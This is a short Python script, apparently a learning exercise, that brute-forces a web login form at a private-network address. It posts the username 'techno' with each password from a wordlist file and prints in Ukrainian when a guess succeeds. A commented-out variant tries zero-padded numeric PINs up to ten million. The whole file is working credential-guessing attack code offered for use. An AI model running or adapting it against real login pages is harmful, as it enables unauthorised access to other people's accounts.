import requests
url="http://192.168.0.107:5000/autorisation"
username="techno"
"""passwords=[
    "aaa",
    "abc",
    "academia",
    "academic",
    "access",
    "ada",
    "123",
    "admin",
    "adrian"
]"""
with open("passwords.txt","r") as f:
    passwords=f.readlines()
for password in passwords:
    data={
        "username":username,
        "password":password.rstrip()
    }
    r=requests.post(url,data)
    if r.url.endswith("/"):
        print(f"Пароль знайдено!!! Логін: {username} пароль:{password.rstrip()}")
        break
    print(f"Пароль {password.rstrip()} невірний")

"""for password in range(10000000):
    if len(str(password))<5:
        p=(5-len(str(password)))*"0"+str(password)
    else:
        p=str(password)
    data={
        "username":username,
        "password":p
    }
    r=requests.post(url,data)
    if r.url.endswith("/"):
        print(f"Пароль знайдено!!! Логін: {username} пароль:{p}")
        break
    if password%1000==0:
        print(f"Пароль {p} невірний")"""